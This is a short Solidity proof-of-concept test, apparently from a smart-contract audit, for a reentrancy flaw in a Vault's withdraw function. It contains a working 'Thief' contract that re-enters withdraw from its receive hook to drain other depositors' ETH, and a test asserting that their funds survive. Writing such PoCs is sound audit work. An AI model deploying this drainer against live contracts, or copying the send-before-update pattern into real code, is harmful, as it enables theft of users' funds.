// SPDX-License-Identifier: MIT
// PoC for S-reentrancy-eth-f8d39f47: withdraw sends ETH before it records the new balance, so a contract can re-enter.
pragma solidity ^0.8.20;

import {Vault} from "../../contracts/Vault.sol";

interface Vm {
    function deal(address who, uint256 amount) external;
}

contract Thief {
    Vault immutable vault;

    constructor(Vault v) payable {
        vault = v;
    }

    function attack() external {
        vault.deposit{value: 1 ether}();
        vault.withdraw(1 ether);
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) vault.withdraw(1 ether);
    }
}

contract ReentrancyPoC {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    // What should be true: after one attacker deposits and withdraws 1 ETH, the others' 5 ETH is still in the vault.
    function test_others_deposits_survive_a_reentrant_withdraw() public {
        Vault vault = new Vault();
        vm.deal(address(this), 6 ether);
        vault.deposit{value: 5 ether}();
        Thief thief = new Thief{value: 1 ether}(vault);
        try thief.attack() {} catch {}
        require(address(vault).balance >= 5 ether, "exploited: the vault was drained by re-entering withdraw");
    }
}
